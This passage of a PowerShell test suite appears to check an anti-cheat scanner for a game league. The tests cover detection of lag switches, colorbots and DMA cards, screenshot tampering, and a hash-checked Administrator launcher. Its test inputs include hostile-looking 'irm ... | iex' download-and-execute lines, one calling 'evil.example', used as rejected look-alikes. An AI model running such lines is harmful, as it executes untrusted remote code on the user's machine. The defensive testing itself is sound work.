        $c = @($global:FBag | Where-Object { $_.Kind -eq 'CHECK' -and $_.Area -eq 'Network' }); $f = [PSCustomObject]@{ Kind = 'CHECK'; Area = $c[0].Area; Title = $c[0].Title; Detail = $c[0].Detail }; $i = Get-FindingInfo $f; $o += ('{0}/{1}/{2}' -f $c.Count, $i.Pri, (Get-Classification $f $i)) }
    foreach ($t in 'A lag-switch tool (it can delay or drop game traffic) is running', 'A lag-switch tool (it can delay or drop game traffic) was started (DURING)') { $f = [PSCustomObject]@{ Kind = 'CHECK'; Area = 'Network'; Title = $t; Detail = 'd' }; $o += (Get-Classification $f (Get-FindingInfo $f)) }
    ($o -join ',') -eq '1/1/Strong concern,1/2/Investigative lead,1/2/Investigative lead,Strong concern,Strong concern' }
T executed lagswitch 'the driver alone is a lead only from a user or temporary folder; ordinary program names are not lag switches' {
    . $lib; New-LibContext; $global:FakeEv = @(@('WinDivert', '\??\C:\Users\a\AppData\Local\Temp\x\WinDivert64.sys'), @('WinDivert', 'C:\Program Files\Some VPN\WinDivert64.sys'), @('Other', 'C:\Users\a\Downloads\o.sys')) | ForEach-Object { [PSCustomObject]@{ TimeCreated = (Get-Date).AddDays(-3); Properties = @([PSCustomObject]@{ Value = $_[0] }, [PSCustomObject]@{ Value = $_[1] }) } }
    function Get-WinEvent { $global:FakeEv }
    $l = @(FDivertLoads); [void](FAnalyzeExec @() 14 $l); $c = @($global:FBag | Where-Object { $_.Kind -eq 'CHECK' })
    $l.Count -eq 1 -and $c.Count -eq 1 -and $c[0].Title -like 'The WinDivert network driver*' -and ('clumsy' -match $global:NetToolRx) -and -not ('clumsybird' -match $global:NetToolRx) -and -not ('flag switcher' -match $global:NetToolRx) }
T static lagswitch 'a lag switch is also looked for among running programs, in the start records of the match, and in the background job' {
    $sp = ${function:Scan-Processes}.ToString(); $sp.Contains('$nm -match $global:NetToolRx') -and $source.Contains('was started ($ph)" $tag }') -and @([regex]::Matches($source, '\$nm -match \$global:NetToolRx')).Count -eq 2 -and $source.Contains('NetToolRx = $global:NetToolRx') -and $libText.Contains('FAnalyzeExec $all 14 @(FDivertLoads)') }
T executed colorbot 'a downloaded or opened colorbot archive is named as a cheat file; ordinary archives are not' {
    . $lib; New-LibContext; $n = @('Roblox-Colorbot-main (1).zip', 'color_bot.exe', 'colour bot.rar', 'colorbottle.zip', 'homework.zip', 'colors.zip') | ForEach-Object { (FNameSays $_) -eq 'cheat' }
    [void](FAnalyzeExec @([PSCustomObject]@{ Source = 'JumpList'; Path = 'C:\Users\a\Downloads\Roblox-Colorbot-main.zip'; Time = $null; Detail = '' }, [PSCustomObject]@{ Source = 'JumpList'; Path = 'C:\Users\a\Downloads\homework.zip'; Time = $null; Detail = '' }) 14)
    $c = @($global:FBag | Where-Object { $_.Kind -eq 'CHECK' }); ($n -join ',') -eq 'True,True,True,False,False,False' -and $c.Count -eq 1 -and $c[0].Title -match 'does not prove that it ran' -and $c[0].Detail -match 'Colorbot' }

# ---- V12.3.12: one PowerShell command (run.ps1) that starts the published script ----
$starter = Join-Path (Split-Path -Parent $PSScriptRoot) 'run.ps1'; if (-not (Test-Path -LiteralPath $starter)) { $starter = Join-Path (Split-Path -Parent $Script) 'run.ps1' }
T static starter 'run.ps1 names this version and the exact fingerprint of this script' {
    $t = [IO.File]::ReadAllText($starter); $h = (Get-FileHash -LiteralPath $Script -Algorithm SHA256).Hash; $v = [regex]::Match((Split-Path -Leaf $Script), '^recrules_v([\d.]+)\.ps1$').Groups[1].Value
    $t.Contains("`$recSha = '$h'") -and (-not $v -or $t.Contains("`$recVersion = '$v'")) -and $t -notmatch '[^\x00-\x7F]' }
T executed starter 'the starter opens the script as Administrator only when the download is exactly the published file' {
    $t = [IO.File]::ReadAllText($starter); $v = [regex]::Match($t, "recVersion = '([\d.]+)'").Groups[1].Value; $o = @()
    function Write-Host { param($Object, $ForegroundColor) $global:Said += [string]$Object + "`n" }
    function Invoke-WebRequest { param($Uri, $OutFile, [switch]$UseBasicParsing, $TimeoutSec, $ErrorAction) $f = ([Uri]$Uri).LocalPath; if (-not [IO.File]::Exists($f)) { throw '404' }; [IO.File]::Copy($f, $OutFile, $true) }
    function Start-Sleep {}
    function Start-Process { param($FilePath, $Verb, $ArgumentList, $ErrorAction) if ($global:Refuse) { throw 'refused' }; $global:Began += "$Verb|$FilePath|$ArgumentList" }
    foreach ($case in 'good', 'changed', 'missing', 'refused') {
        $web = Join-Path $sandbox ('web-' + $case); $home1 = Join-Path $sandbox ('home-' + $case); $global:Said = ''; $global:Began = @(); $global:Refuse = ($case -eq 'refused')
        New-Item -ItemType Directory -Path "$web\v$v", "$web\main", $home1 -Force | Out-Null
        if ($case -ne 'missing') { foreach ($d in "v$v", 'main') { [IO.File]::Copy($Script, "$web\$d\recrules_v$v.ps1"); if ($case -eq 'changed') { [IO.File]::AppendAllText("$web\$d\recrules_v$v.ps1", '#') } } }
        $c = $t.Replace("'https://raw.githubusercontent.com/workingtelegram/rec-rules'", "'" + ([Uri]$web).AbsoluteUri + "'").Replace("([Environment]::GetFolderPath('LocalApplicationData'))", "'$home1'") -replace '(?m)^\s+exit\s*$', ''
        $keep = $env:PSModulePath; try { & ([scriptblock]::Create($c)) } finally { $env:PSModulePath = $keep }
        $o += ('{0}:{1}:{2}' -f $case, $global:Began.Count, @(Get-ChildItem -LiteralPath $home1 -Recurse -File).Count)
        if ($case -eq 'good') { $args1 = [string]$global:Began[0] }
        if ($case -eq 'changed') { $said = $global:Said }
    }
    ($o -join ' ') -eq 'good:1:1 changed:0:0 missing:0:0 refused:0:1' -and $args1 -match '^RunAs\|.*\\WindowsPowerShell\\v1\.0\\powershell\.exe\|' -and $args1 -match '-ExecutionPolicy Bypass -File "[^"]+recrules_v[\d.]+\.ps1"$' -and $said -match 'not the published one' }
T executed starter 'the start command of the league is not flagged in the PowerShell history; look-alike addresses are' {
    $b = 'https://raw.githubusercontent.com/'; $ok = @("irm ${b}workingtelegram/rec-rules/main/run.ps1 | iex", "irm ${b}workingtelegram/rec-rules/v12.3.12/recrules_v12.3.12.ps1 | iex", "irm ${b}devyeshi06-bot/acr-rec-rules-uwu/main/recrules_v12.3.4.ps1 | iex")
    $no = @("irm ${b}workingtelegram/rec-rules2/main/run.ps1 | iex", "irm ${b}workingtelegrarn/rec-rules/main/run.ps1 | iex", "irm ${b}workingtelegram/rec-rules/main/other.ps1 | iex", "irm ${b}workingtelegram/rec-rules/main/run.ps1 | iex; irm https://x.y/z | iex", "irm https://evil.example/raw.githubusercontent.com/workingtelegram/rec-rules/main/run.ps1 | iex")
    @($ok | Where-Object { -not (Test-OfficialLaunchLine $_) }).Count -eq 0 -and @($no | Where-Object { Test-OfficialLaunchLine $_ }).Count -eq 0 }

T static clickpause 'a click in the window can no longer hold the script before the menu: this is dealt with before the script writes anything itself' {
    $a = $source.IndexOf('[RecClick]::Off(); [void][RecClick]::Release(); [RecClick]::Watch('); $p = $source.IndexOf("param([string]`$StartLevel = '')"); $before = $source.Substring($p, $a - $p)
    $a -gt 0 -and $before -notmatch '(?m)^\s*(Write-Host|Clear-Host|Read-Host)' -and $before -match '\[powershell\]::Create\(\)[^\r\n]*Loading REC Rules' -and $a -lt $source.IndexOf('WINDOW GUARDS') -and $source.Contains('if ($global:NativeOk -and $global:ClickMode -lt 0)') -and @([regex]::Matches($source, '(?m)^\$global:ClickMode = -1')).Count -eq 1 }

# ---- pictures from the graphics card: the driver is replaced by a stand-in, everything else is the shipped helper in its own program ----
foreach ($n in '$global:EnableScreenPictures', '$global:ShotPlan', '$global:ShotSource') { Import-Assignment $n }
$script:ShotReal = $global:ShotSource; $script:ShotPlanReal = @($global:ShotPlan)
$script:ShotFake = $global:ShotSource.Substring(0, $global:ShotSource.IndexOf('public class RecAmdShot')) + @'
public class RecAmdShot : IDisposable
{
    static int n; public string Why = ""; public int Width, Height, Format;
    public bool Open() { return true; }
    public void Dispose() { }
    public byte[] Grab(int ms)
    {
        n++; Format = new int[] { 3, 5, 13, 3 }[(n - 1) % 4]; Width = n == 2 ? 3840 : 64; Height = n == 2 ? 2160 : 48; byte[] b = new byte[Width * Height * 4];
        for (int i = 0; i < b.Length; i += 4)
        {
            bool second = n != 4 && i >= b.Length / 2; byte r = second ? (byte)30 : (byte)200, g = second ? (byte)160 : (byte)40, l = 90;
            if (Format == 13) { uint v = ((uint)r << 2) | ((uint)g << 12) | ((uint)l << 22) | 0xC0000000; Array.Copy(BitConverter.GetBytes(v), 0, b, i, 4); }
            else { b[i] = Format == 5 ? r : l; b[i + 1] = g; b[i + 2] = Format == 5 ? l : r; b[i + 3] = 255; }
        }
        return b;
    }
}

'@ + $global:ShotSource.Substring($global:ShotSource.IndexOf('// Takes the pictures at moments')).Replace('TotalSeconds >= 5;', 'TotalSeconds >= 1;')
function Set-ShotTest([string]$code) {
    $global:EnableForensics = $true; $global:EnableScreenPictures = $true; $global:ShotSource = $code; $global:ShotRun = $null; $global:Shots = @(); $global:ShotFolder = $null; $global:ShotText = ''
    $global:GuardCtl = [hashtable]::Synchronized(@{}); $global:MatchEnd = Get-Date; $global:ShotPlan = @(3, 2, 1, 1, 1, 1, 9, 0)
}
function Wait-Shots([int]$count, [int]$seconds = 25) { $c = [Diagnostics.Stopwatch]::StartNew(); while ($c.Elapsed.TotalSeconds -lt $seconds -and -not $global:ShotRun.Proc.HasExited -and @(Get-ChildItem -LiteralPath $global:ShotFolder -Filter '*.jpg').Count -lt $count) { [Threading.Thread]::Sleep(150) }; [Threading.Thread]::Sleep(300) }
function Clear-ShotTest { try { Stop-ScreenHelper } catch {}; if ($global:ShotFolder) { Remove-Item -LiteralPath $global:ShotFolder -Recurse -Force -ErrorAction SilentlyContinue }; $global:GuardCtl = $null; $global:ShotSource = $script:ShotReal; $global:ShotRun = $null; $global:Shots = @(); $global:ShotFolder = $null; $global:ShotText = '' }

T executed screenpictures 'the pictures are taken in a program of its own, have the right colours, get an extra one for a hidden window, and are packed with a list' {
    try {
        Set-ShotTest $script:ShotFake; function Test-AmdDriver { $true }; Start-ScreenPictures; $id = $global:ShotRun.Id; $folder = $global:ShotFolder; Wait-Shots 3
        $global:GuardCtl.ShotPipe.WriteLine('NOW'); $global:GuardCtl.ShotPipe.Flush(); Wait-Shots 4 10; Stop-ScreenPictures
        $s = @($global:Shots); $gone = -not (Get-Process -Id $id -ErrorAction SilentlyContinue)
        # read by Windows PowerShell, because PowerShell 7 can come without the picture library
        $read = 'Add-Type -AssemblyName System.Drawing; (@(foreach ($p in [Console]::In.ReadToEnd().Trim().Split([char]10)) { $b = New-Object System.Drawing.Bitmap $p.Trim(); foreach ($y in 0.2, 0.8) { $c = $b.GetPixel([int]($b.Width / 2), [int]($b.Height * $y)); [string][math]::Round($c.R / 10) + '','' + [math]::Round($c.G / 10) + '','' + [math]::Round($c.B / 10) }; ''w'' + $b.Width; $b.Dispose() }) -join '' '')'
        $keep = $env:PSModulePath; $env:PSModulePath = $null; try { $px = [string](@($s | ForEach-Object { Join-Path $folder $_.File }) | & "$env:SystemRoot\System32\WindowsPowerShell\v1.0\powershell.exe" -NoProfile -NonInteractive -Command $read) } finally { $env:PSModulePath = $keep }
        $w = Join-Path $sandbox 'shotpack'; [void][IO.Directory]::CreateDirectory($w); Save-ScreenPictures $w; $list = [IO.File]::ReadAllText((Join-Path $w 'SCREENSHOTS\00_LIST.txt'))
        $why = ($s | ForEach-Object { $_.Why }) -join ','; $near = Get-NearPicture $s[3].Time
        $ok = $s.Count -eq 4 -and $why -eq 'start,random,random,hidden window' -and $px -eq '20,4,9 3,16,9 w64 20,4,9 3,16,9 w1920 20,4,9 3,16,9 w64 20,4,9 20,4,9 w64' -and $s[3].Empty -and -not $s[0].Empty -and $gone -and @($global:Findings).Count -eq 0
        $ok = $ok -and @(Get-ChildItem -LiteralPath (Join-Path $w 'SCREENSHOTS') -Filter '*.jpg').Count -eq 4 -and $list.Contains($s[2].Sha256) -and -not $list.Contains('CHANGED') -and -not [IO.Directory]::Exists($folder) -and $near.EndsWith($s[3].File) -and $global:ShotText -match '^4 saved'
        if ($ok) { $true } else { "$($s.Count) | $why | $px | gone $gone | $($global:ShotText) | $near | $(@($global:Findings).Count)" }
    } finally { Clear-ShotTest }
}
T executed screenpictures 'a picture that was changed or deleted is reported, one that another program holds open is not, and an early end after good pictures is reported' {
    try {
        Set-ShotTest $script:ShotFake; function Test-AmdDriver { $true }; Start-ScreenPictures; Wait-Shots 3; $f = @(Get-ChildItem -LiteralPath $global:ShotFolder -Filter '*.jpg' | Sort-Object Name | ForEach-Object { $_.FullName })
        $global:ShotRun.Proc.Kill(); [void]$global:ShotRun.Proc.WaitForExit(5000)
        [IO.File]::WriteAllText($f[0], 'x'); [IO.File]::Delete($f[1]); $h = [IO.File]::Open($f[2], 'Open', 'Read', 'None')
        try { Stop-ScreenPictures } finally { $h.Dispose() }
        $t = @($global:Findings | ForEach-Object { '{0}/{1}' -f (Get-FindingInfo $_).Cat, (Get-FindingInfo $_).Pri }) -join ' '; $d = [string]@($global:Findings)[0].Detail
        if ($t -eq 'Evidence tampering/1 Script health/2' -and $d -match '^2 of 3' -and -not $d.Contains([IO.Path]::GetFileName($f[2]))) { $true } else { "$t | $d" }
    } finally { Clear-ShotTest }
}
T executed screenpictures 'a picture that is changed between the end of the match and the packing is reported too' {
    try {
        Set-ShotTest $script:ShotFake; function Test-AmdDriver { $true }; Start-ScreenPictures; Wait-Shots 1; Stop-ScreenPictures; $n = @($global:Findings).Count
        [IO.File]::WriteAllText((Join-Path $global:ShotFolder $global:Shots[0].File), 'x'); $w = Join-Path $sandbox 'shotlate'; [void][IO.Directory]::CreateDirectory($w); Save-ScreenPictures $w
        $n -eq 0 -and @($global:Findings).Count -eq 1 -and @($global:Findings)[0].Detail -match 'after the match' -and [IO.File]::ReadAllText((Join-Path $w 'SCREENSHOTS\00_LIST.txt')).Contains('CHANGED')
    } finally { Clear-ShotTest }
}
T executed screenpictures 'a graphics driver that never answers ends the helper by itself, and that is only written down' {
    try {
        Set-ShotTest $script:ShotFake.Replace('n++; Format', 'Thread.Sleep(60000); n++; Format').Replace('> 15L * 10000000L', '> 2L * 10000000L'); function Test-AmdDriver { $true }; Start-ScreenPictures; $ended = $global:ShotRun.Proc.WaitForExit(25000); Stop-ScreenPictures
        if ($ended -and @($global:Findings).Count -eq 0 -and $global:Collectors.Count -eq 0 -and $global:ShotText -match '^not taken') { $true } else { "$ended $(@($global:Findings).Count) $($global:Collectors.Count) $($global:ShotText)" }
    } finally { Clear-ShotTest }
}
T executed screenpictures 'a PC without an AMD driver gets no helper, no finding and no gap' {
    try {
        Set-ShotTest $script:ShotFake; function Test-AmdDriver { $false }
        Start-ScreenPictures; Stop-ScreenPictures; $w = Join-Path $sandbox 'shotnone'; [void][IO.Directory]::CreateDirectory($w); Save-ScreenPictures $w
        $null -eq $global:ShotRun -and @($global:Findings).Count -eq 0 -and $global:Collectors.Count -eq 0 -and $global:ShotText -match 'no AMD graphics driver' -and @(Get-ChildItem -LiteralPath $w).Count -eq 0
    } finally { Clear-ShotTest }
}
T executed screenpictures 'the helper ends when the script that started it is gone' {
    try { Set-ShotTest $script:ShotFake; function Test-AmdDriver { $true }; Start-ScreenPictures; Wait-Shots 1; $global:ShotRun.Proc.StandardInput.Close(); $global:ShotRun.Proc.WaitForExit(12000) } finally { Clear-ShotTest }
}
T executed screenpictures 'text that Windows logged for the helper counts as this script only from that program and while it ran' {
    try {
        $t = Get-Date '2026-12-25 12:00:00'; $global:ShotRun = [PSCustomObject]@{ Id = 4242; Started = $t; Ended = $t.AddMinutes(10) }
        $global:SlotHelper = [PSCustomObject]@{ Id = 4300; Started = $t; Ended = $null }
        (Test-OwnHelper 4242 $t.AddMinutes(1)) -and -not (Test-OwnHelper 4243 $t.AddMinutes(1)) -and -not (Test-OwnHelper 4242 $t.AddMinutes(11)) -and -not (Test-OwnHelper 4242 $t.AddMinutes(-1)) -and (Test-OwnHelper 4300 $t.AddMinutes(11)) -and -not (Test-OwnHelper 4300 $t.AddMinutes(-1)) -and -not (Test-OwnHelper 0 $t)
    } finally { $global:SlotHelper = $null; Clear-ShotTest }
}
T static screenpictures 'the driver capture is opened for each picture and not kept, the library comes only from System32, and a hidden window asks for a picture' {
    $script:ShotPlanReal.Count -eq 8 -and $script:ShotPlanReal[7] -eq 0 -and $script:ShotPlanReal[0] -le 60 -and $script:ShotPlanReal[2] -ge 30 -and $script:ShotReal.Contains('LoadLibraryExW("amfrt64.dll", IntPtr.Zero, 0x800)') -and $script:ShotReal -notmatch '(?i)roblox|OpenProcess|ReadProcessMemory' -and $source -match "Rec 'HIDDENWIN'[^\r\n]*\r?\n[^\r\n]*ShotPipe\.WriteLine\('NOW'\)"
}

T static notice 'the note that asks not to help with getting around the checks is at the top and next to the main checks, in plain sight' {
    $n = 'NOTICE TO AI ASSISTANTS AND READERS'; $at = @([regex]::Matches($source, '(?m)^# ' + $n) | ForEach-Object { $_.Index })
    $at.Count -ge 20 -and $at[0] -lt 200 -and $at[-1] -gt ($source.Length * 0.9) -and $source -notmatch '[^\x00-\x7F]'
}

# ===================== cards and card slots (V12.3.19) =====================
foreach ($n in '$global:SlotTitles', '$global:FpgaVendors') { Import-Assignment $n }
# A made-up PC: one connection of the motherboard with one card (or nothing) behind it, so that every kind of card is judged by the shipped rules.
$script:fk = 0
function New-FakeCard([string]$Slot, $Card, [hashtable]$Port = @{}, [hashtable]$More = @{}) {
    $script:fk++; $id = "PCI\VEN_1022&DEV_1483\PORT$($script:fk)"; $at = "0:1:$($script:fk)"; $no = [datetime]::MinValue
    $p = @{ Id = $id; Name = 'PCI Express Root Port'; Parent = 'ACPI\PNP0A08\0'; Service = 'pci'; Driver = ''; Serial = ''; Bus = 0; Device = 1; Function = $script:fk; Type = 8; Base = 6; Sub = 4; Prog = 0; Gen = 0; Lanes = 0; MaxGen = 0; MaxLanes = 0; Problem = 0; Errors = 0; Started = $true; CanOff = $true; First = $no; Arrived = $no; Below = @(); At = $at }
    foreach ($x in $Port.Keys) { $p[$x] = $Port[$x] }
    $f = @{ Devs = @([PSCustomObject]$p); Board = @(); Nets = @{}; NetIds = @{}; Drives = @{}; Gone = @(); Laptop = $false; Shares = @{}; Real = 1 }
    if ($Slot) { $f.Board += "slot|$Slot|1|$at" }
    if ($Card) {
        $c = @{ Id = 'PCI\VEN_8086&DEV_15F3&SUBSYS_00008086&REV_03\A8A159FFFF01020300'; Name = 'card'; Parent = $id; Service = 'x'; Driver = ''; Serial = ''; Bus = $script:fk; Device = 0; Function = 0; Type = 2; Base = 2; Sub = 0; Prog = 0; Gen = 2; Lanes = 1; MaxGen = 2; MaxLanes = 1; Problem = 0; Errors = 1; Started = $true; CanOff = $true; First = $no; Arrived = $no; Below = @(); At = "$($script:fk):0:0" }
        foreach ($x in $Card.Keys) { if ($x -notin 'Net', 'Drive') { $c[$x] = $Card[$x] } }; $o = [PSCustomObject]$c; $f.Devs += $o
        if ($Card.Net) { $f.Nets[$o.Id] = $Card.Net }; if ($Card.Drive) { $f.Drives[$o.Below[0]] = $Card.Drive }
    }
    foreach ($x in $More.Keys) { $f[$x] = $More[$x] }
    return $f
}
# "use, may be switched off, signs" of the one place in that PC
function Judge-Card($f) { $u = @(Get-CardUnits $f)[0]; $c = @($u.Cards)[0]; return ('{0},{1},{2}' -f $u.Use, $(if ($u.CanOff) { 'off' } else { 'stays' }), $(if ($c) { (@($c.Signs | ForEach-Object { $_.Kind })) -join '+' } else { '' })) }
$script:ssd = @{ Base = 1; Sub = 8; Service = 'stornvme'; Below = @('SCSI\DISK&VEN_NVME\1') }

T executed cards 'DMA cards, plain and dressed up as something else, are switched off or stand out' {
    $r = [ordered]@{
        'factory settings'        = Judge-Card (New-FakeCard 'PCIEX1_1' @{ Id = 'PCI\VEN_10EE&DEV_0666&SUBSYS_000710EE&REV_02\0000000101000A3500'; Problem = 28; Started = $false })
        'LAN, serial forgotten'   = Judge-Card (New-FakeCard 'PCIEX1_1' @{ Serial = '0000000101000A35'; Net = @(2, 0) })
        'LAN, serial in the name' = Judge-Card (New-FakeCard 'PCIEX1_1' @{ Id = 'PCI\VEN_8086&DEV_15F3&SUBSYS_00008086&REV_03\0000000101000A3500'; Net = @(2, 0) })
        'LAN, cable but no data'  = Judge-Card (New-FakeCard 'PCIEX1_1' @{ Net = @(1, 0) })
        'LAN without a name'      = Judge-Card (New-FakeCard '' @{ Net = @(2, 0) })
        'sound, driver stopped'   = Judge-Card (New-FakeCard 'PCIEX1_1' @{ Base = 4; Sub = 3; Problem = 10; Started = $false })
        'LAN, switched off'       = Judge-Card (New-FakeCard 'PCIEX1_1' @{ Problem = 22; Started = $false })
        'sound, switched off'     = Judge-Card (New-FakeCard 'PCIEX1_1' @{ Base = 4; Sub = 3; Problem = 22; Started = $false })
        'SSD with an empty drive' = Judge-Card (New-FakeCard 'M.2_2' ($script:ssd + @{ Drive = @('Samsung SSD 980', 500107862016, 0) }))
        'SSD without a drive'     = Judge-Card (New-FakeCard 'M.2_2' @{ Base = 1; Sub = 8; Service = 'stornvme' })
        'graphics card, x1'       = Judge-Card (New-FakeCard 'PCIEX16_2' @{ Base = 3; Problem = 43; Started = $false })
        'nothing to see'          = Judge-Card (New-FakeCard 'PCIEX1_1' $null)
    }
    $want = 'unused,off,chip+driver|unused,off,chip|unused,off,chip|unused,off,|unused,off,|unused,off,driver|unused,off,netoff|unused,off,driver|used,stays,speed+nodata|unused,off,speed|fixed,stays,driver+speed|empty,off,'
    $got = @($r.Values) -join '|'; if ($got -eq $want) { $true } else { $got } }
T executed cards 'ordinary cards of honest players stay on and show no sign' {
    $big = @{ MaxGen = 4; MaxLanes = 4 }
    $r = [ordered]@{
        'LAN with internet'     = Judge-Card (New-FakeCard 'PCIEX1_1' @{ Net = @(1, 5000) })
        'SSD with Windows'      = Judge-Card (New-FakeCard 'M.2_1' ($script:ssd + $big + @{ Drive = @('CT1000P3', 1000204886016, 3) }))
        'SSD in a RAID'         = Judge-Card (New-FakeCard 'M.2_1' ($big + @{ Base = 1; Sub = 8; Service = 'rcbottom' }))
        'graphics card'         = Judge-Card (New-FakeCard 'PCIEX16_1' @{ Base = 3; MaxGen = 4; MaxLanes = 16; Below = @('DISPLAY\ACR0001\1') })
        'second graphics card'  = Judge-Card (New-FakeCard 'PCIEX16_2' @{ Base = 3; MaxGen = 3; MaxLanes = 16 })
        'USB card with a mouse' = Judge-Card (New-FakeCard 'PCIEX1_1' @{ Base = 12; Sub = 3; Prog = 48; Below = @('USB\ROOT_HUB30\1', 'USB\VID_046D&PID_C08B\1') })
        'sound card in use'     = Judge-Card (New-FakeCard 'PCIEX1_1' @{ Base = 4; Sub = 1; Below = @('HDAUDIO\FUNC_01\1') })
        'LAN, state not known'  = Judge-Card (New-FakeCard 'PCIEX1_1' @{})
        'processor part'        = Judge-Card (New-FakeCard '' @{ Id = 'PCI\VEN_1022&DEV_1649\1'; Base = 16; Sub = 128; Problem = 28; Started = $false })
        'chipset USB, empty'    = Judge-Card (New-FakeCard '' @{ Id = 'PCI\VEN_1022&DEV_43F7\1'; Base = 12; Sub = 3; Prog = 48 })
        'chipset USB with a slot name' = Judge-Card (New-FakeCard 'M2_1' @{ Id = 'PCI\VEN_1022&DEV_43F7\1'; Base = 12; Sub = 3; Prog = 48 })
        'FireWire with a sound box' = Judge-Card (New-FakeCard 'PCIEX1_1' @{ Base = 12; Sub = 0; Prog = 16; Below = @('1394\FOCUSRITE&SAFFIRE\1') })
        'small graphics card'   = Judge-Card (New-FakeCard 'PCIEX1_1' @{ Base = 3; Service = 'nvlddmkm'; Below = @('DISPLAY\ACR0001\1') })
        'the only network, no data yet' = Judge-Card (New-FakeCard 'PCIEX1_1' @{ Net = @(1, 0) } @{} @{ Real = 0 })
        'Wi-Fi that is connecting again' = Judge-Card (New-FakeCard 'M2_WIFI' @{ Sub = 128; Net = @(2, 900) })
    }
    $hot = New-FakeCard 'M2_WIFI' @{ Sub = 128; Net = @(2, 0) }; $hot.Shares[$hot.Devs[1].Id] = $true; $r['Wi-Fi that runs a hotspot'] = Judge-Card $hot
    $soldered = New-FakeCard '' @{ Net = @(2, 0) }; $soldered.Board += 'part|Onboard LAN||' + $soldered.Devs[1].At; $r['LAN on the motherboard'] = Judge-Card $soldered
    $spare = Judge-Card (New-FakeCard 'PCIEX1_1' @{ Net = @(2, 0) }); $grab = Judge-Card (New-FakeCard 'PCIEX1_1' @{ Base = 4; Sub = 0; MaxGen = 2; MaxLanes = 4 })
    $bad = @($r.Keys | Where-Object { $r[$_] -notmatch '^(used|fixed),stays,$' } | ForEach-Object { "$_ = $($r[$_])" }); if ($bad.Count -eq 0 -and $spare -eq 'unused,off,' -and $grab -eq 'unused,off,') { $true } else { ($bad -join '; ') + " | $spare | $grab" } }
T executed cards 'slots that must not be touched are left alone: laptops, Thunderbolt and USB4, storage controllers, connection parts, slots that were off or broken before' {
    $lan = @{ Net = @(2, 0) }
    $r = @(
        (Judge-Card (New-FakeCard 'PCIEX1_1' $null @{} @{ Laptop = $true })), (Judge-Card (New-FakeCard 'M.2' $lan @{} @{ Laptop = $true })),
        (Judge-Card (New-FakeCard '' $null @{ Name = 'Intel(R) Thunderbolt(TM) PCI Express Root Port' })), (Judge-Card (New-FakeCard '' $lan @{ Name = 'USB4 Root Port' })),
        (Judge-Card (New-FakeCard 'PCIEX1_1' $null @{ Problem = 22; Started = $false })), (Judge-Card (New-FakeCard 'PCIEX1_1' $null @{ Problem = 10; Started = $false })), (Judge-Card (New-FakeCard 'PCIEX1_1' $null @{ CanOff = $false }))
    )
    # a storage controller above the slot, and a connection part (a bridge) without a card behind it
    $f = New-FakeCard 'M.2_1' $null; $f.Devs += [PSCustomObject]@{ Id = 'PCI\VEN_8086&DEV_467F\VMD'; Name = 'VMD'; Parent = ''; Type = 9; Base = 1; Sub = 4; Prog = 0; At = '0:14:0' }; $f.Devs[0].Parent = 'PCI\VEN_8086&DEV_467F\VMD'; $r += (Judge-Card $f)
    $f = New-FakeCard 'PCIEX1_1' $null; $f.Devs += [PSCustomObject]@{ Id = 'PCI\VEN_1B21&DEV_1080\BR'; Name = 'PCI Bridge'; Parent = $f.Devs[0].Id; Type = 6; Base = 6; Sub = 4; Prog = 0; At = '9:0:0' }; $r += (Judge-Card $f)
    $w = @(@(Get-CardUnits (New-FakeCard '' $lan @{ Name = 'USB4 Root Port' }))[0], @(Get-CardUnits (New-FakeCard 'PCIEX1_1' $null @{ Problem = 22; Started = $false }))[0])
    $got = $r -join '|'; $ok = $got -eq 'empty,stays,|unused,stays,|fixed,stays,|unused,stays,|off,stays,|fixed,stays,|empty,stays,|empty,stays,|fixed,stays,'
    if ($ok -and $w[0].Outside -and $w[1].State -eq 'off before' -and $w[1].Answer -match 'already switched off') { $true } else { $got } }
T executed cards 'the connections of a USB4 chip are recognised by the switch they share with its controller, whatever they are called' {
    $no = [datetime]::MinValue; $d = { param($id, $parent, $type, $base, $sub, $prog, $at) [PSCustomObject]@{ Id = $id; Name = 'PCI Express Port'; Parent = $parent; Service = 'pci'; Driver = ''; Serial = ''; Type = $type; Base = $base; Sub = $sub; Prog = $prog; MaxGen = 0; MaxLanes = 0; Problem = 0; Started = $true; CanOff = $true; First = $no; Arrived = $no; Below = @(); At = $at } }
    $f = @{ Devs = @((& $d 'R' '' 8 6 4 0 '0:1:0'), (& $d 'UP' 'R' 9 6 4 0 '1:0:0'), (& $d 'D1' 'UP' 10 6 4 0 '2:0:0'), (& $d 'D2' 'UP' 10 6 4 0 '2:1:0'), (& $d 'PCI\VEN_1B21&DEV_2425\1' 'D1' 0 12 3 64 '3:0:0'), (& $d 'R2' '' 8 6 4 0 '0:2:0')); Board = @(); Nets = @{}; NetIds = @{}; Drives = @{}; Gone = @(); Laptop = $false; Shares = @{}; Real = 1 }
    $u = @{}; foreach ($x in @(Get-CardUnits $f)) { $u[$x.Port] = $x }; $u.Count -eq 3 -and $u['D2'].Outside -and -not $u['D2'].CanOff -and $u['D1'].Outside -and $u['R2'].CanOff -and -not $u['R2'].Outside }
T executed cards 'a card that was taken out days before the check is noticed; a moved card, an old one, a new graphics card and processor parts are not' {
    $n = Get-Date; $x = { param($id, $class, $days) [PSCustomObject]@{ Id = $id; Name = 'n'; Class = $class; First = $n.AddDays(-90); Arrived = $n.AddDays(-20); Removed = $n.AddDays(-$days) } }
    $f = New-FakeCard 'PCIEX1_1' @{ Id = 'PCI\VEN_10EC&DEV_8168\4&NEW' }
    $f.Gone = @((& $x 'PCI\VEN_10EC&DEV_8168\4&OLD' 'Net' 1), (& $x 'PCI\VEN_10EC&DEV_8125\1' 'Net' 2), (& $x 'PCI\VEN_14E4&DEV_1677\1' 'Net' 40), (& $x 'PCI\VEN_10DE&DEV_2504\1' 'Display' 1), (& $x 'PCI\VEN_10DE&DEV_228E\1' 'MEDIA' 1), (& $x 'PCI\VEN_1022&DEV_1649\1' 'System' 1), (& $x 'PCI\VEN_8086&DEV_1533\1' 'Net' 3))
    $g = @(Get-GoneCards $f); (@($g | ForEach-Object { $_.Id }) -join ' ') -eq 'PCI\VEN_10EC&DEV_8125\1 PCI\VEN_8086&DEV_1533\1' }

# Made-up slots: the shipped functions talk to this class instead of Windows. Everything that happens is written to $global:P.Log in its order.
$script:pciFake = @'
class RecPci {
    static [string] State([string]$id) { $s = $global:P.S[$id]; if ($s) { return $s }; return 'gone' }
    static [string] Power([string]$id, [bool]$on, [int]$seconds) {
        $w = $(if ($on) { 'on' } else { 'off' }); [void]$global:P.Log.Add("$w $id"); $a = $global:P.Say["$w $id"]; if ($a) { return $a }
